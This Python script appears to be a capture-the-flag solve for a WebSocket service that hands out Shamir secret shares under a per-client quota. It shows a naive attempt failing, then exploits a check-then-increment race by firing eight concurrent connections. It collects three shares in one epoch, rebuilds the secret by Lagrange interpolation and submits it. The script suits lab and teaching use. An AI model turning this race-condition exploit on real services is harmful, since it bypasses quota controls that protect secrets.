import asyncio
import json
import sys

import websockets

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 5000
URL = f"ws://{HOST}:{PORT}/ws"

P = 2305843009213693951


def lagrange_at_zero(points):
    secret = 0
    for i, (xi, yi) in enumerate(points):
        num, den = 1, 1
        for j, (xj, _) in enumerate(points):
            if i == j:
                continue
            num = (num * (-xj)) % P
            den = (den * (xi - xj)) % P
        secret = (secret + yi * num * pow(den, P - 2, P)) % P
    return secret % P


async def fetch_share():
    ws = await websockets.connect(URL)
    msg = json.loads(await ws.recv())
    return ws, msg


async def naive_sequential_demo():
    """The 'obvious' reading of the docs: open 3 connections one at a time.
    This is expected to FAIL on the 3rd -- proving the challenge is not
    solvable by the trivial single-shot approach."""
    print("=== naive sequential attempt (expect failure on #3) ===")
    for i in range(3):
        ws, msg = await fetch_share()
        print(f"  conn {i}: {msg.get('type')} epoch={msg.get('epoch_id')}")
        await ws.close()


async def race_exploit(n=8):
    """The real bug: issue_share() does a quota check, then an await (simulated
    consensus-log latency), then commits the increment. Firing N connections
    concurrently lets all N observe the pre-increment count and all pass the
    cap check before any of them commits."""
    print(f"=== racing {n} concurrent connections for a 3rd share ===")
    pairs = await asyncio.gather(*(fetch_share() for _ in range(n)))

    shares_by_epoch = {}
    conns = []
    for ws, msg in pairs:
        conns.append(ws)
        if msg.get("type") == "share":
            # x/y arrive as strings (they exceed JS-safe-integer range); int() them.
            shares_by_epoch.setdefault(msg["epoch_id"], []).append((int(msg["x"]), int(msg["y"])))
        print(f"  {msg.get('type')} epoch={msg.get('epoch_id')} x={msg.get('x', '')}")

    best_epoch, best_points = None, []
    for eid, pts in shares_by_epoch.items():
        if len(pts) >= 3 and len(pts) > len(best_points):
            best_epoch, best_points = eid, pts

    if best_epoch is None:
        print("  race did not yield 3 shares in a single epoch this round.")
        for ws in conns:
            await ws.close()
        return False

    points = best_points[:3]
    secret = lagrange_at_zero(points)
    print(f"  epoch={best_epoch} points={points}")
    print(f"  reconstructed secret c0={secret}")

    submit_ws = conns[0]
    await submit_ws.send(json.dumps({"type": "reconstruct", "epoch_id": best_epoch, "points": points}))
    resp = json.loads(await submit_ws.recv())
    print(f"  server response: {resp}")

    for ws in conns:
        await ws.close()
    return resp.get("type") == "success"


async def main():
    await naive_sequential_demo()
    for attempt in range(6):
        if await race_exploit(n=8):
            return True
        await asyncio.sleep(1.0)
    return False


if __name__ == "__main__":
    ok = asyncio.run(main())
    sys.exit(0 if ok else 1)
